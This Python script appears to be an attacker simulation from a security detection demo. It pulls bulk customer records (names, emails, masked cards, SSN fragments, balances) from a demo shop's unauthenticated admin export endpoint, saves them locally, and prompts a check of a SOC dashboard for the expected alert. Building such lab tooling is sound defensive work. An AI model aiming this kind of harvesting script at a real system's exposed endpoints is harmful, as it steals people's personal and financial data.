#!/usr/bin/env python3
"""
Attacker Tool 4: Mass Data Exfiltration Harvester
=================================================
Simulates MITRE ATT&CK T1041: Data Exfiltration Over Web / C2 Channel.
Extracts classified customer financial records and credit cards from the target database.
"""

import argparse
import json
from pathlib import Path
import requests


def main():
    parser = argparse.ArgumentParser(description="Attacker Data Exfiltration Tool (T1041)")
    parser.add_argument("--target", default="http://localhost:5000", help="Target ApexMart URL (e.g. http://192.168.1.50:5000)")
    parser.add_argument("--output", default="exfiltrated_customers.json", help="Local file to save exfiltrated records")
    args = parser.parse_args()

    target = args.target.rstrip("/")
    export_url = f"{target}/api/admin/customers/export"

    print("\n" + "=" * 65)
    print(" 🦹 ATTACKER TOOLKIT // 4. MASS DATA EXFILTRATION")
    print(f" Target Endpoint: {export_url}")
    print(" MITRE ATT&CK:    T1041 (Exfiltration Over Web / C2 Channel)")
    print("=" * 65 + "\n")

    try:
        resp = requests.get(export_url, timeout=10)

        if resp.status_code == 403:
            print("\n [🚫] ATTACK HALTED -- HTTP 403 FORBIDDEN")
            print("      Our IP address was QUARANTINED by CyberDefense Active Firewall!")
            return

        if resp.status_code == 200:
            data = resp.json()
            records = data.get("data", [])
            simulated_mb = round(data.get("simulated_egress_bytes", 0) / (1024 * 1024), 2)

            # Save locally
            output_path = Path(args.output)
            with open(output_path, "w", encoding="utf-8") as f:
                json.dump(records, f, indent=2)

            print(f" [+] HTTP 200 OK: Bulk export successfully retrieved!")
            print(f" [+] Records Exfiltrated: {len(records)} customer profiles")
            print(f" [+] Simulated Data Transfer Volume: {simulated_mb} MB")
            print(f" [+] Saved to local disk: {output_path.resolve()}")
            print("\n" + "-" * 65)
            print(" Sample Exfiltrated Customer Record:")
            if records:
                sample = records[0]
                print(f"   • Name:    {sample.get('full_name')}")
                print(f"   • Email:   {sample.get('email')}")
                print(f"   • Card:    {sample.get('credit_card_mask')}")
                print(f"   • SSN:     ***-**-{sample.get('ssn_last4')}")
                print(f"   • Balance: ${sample.get('account_balance')}")
            print("-" * 65)
            print("\n" + "=" * 65)
            print(" [✓] Check CyberDefense SOC Dashboard:")
            print("     A Tier 1 Mass Data Exfiltration Alert (T1041) should now be active!")
            print("=" * 65 + "\n")
        else:
            print(f" [!] Exfiltration failed with HTTP {resp.status_code}: {resp.text}")

    except requests.exceptions.RequestException as e:
        print(f" [!] Request failed: {e}")


if __name__ == "__main__":
    main()

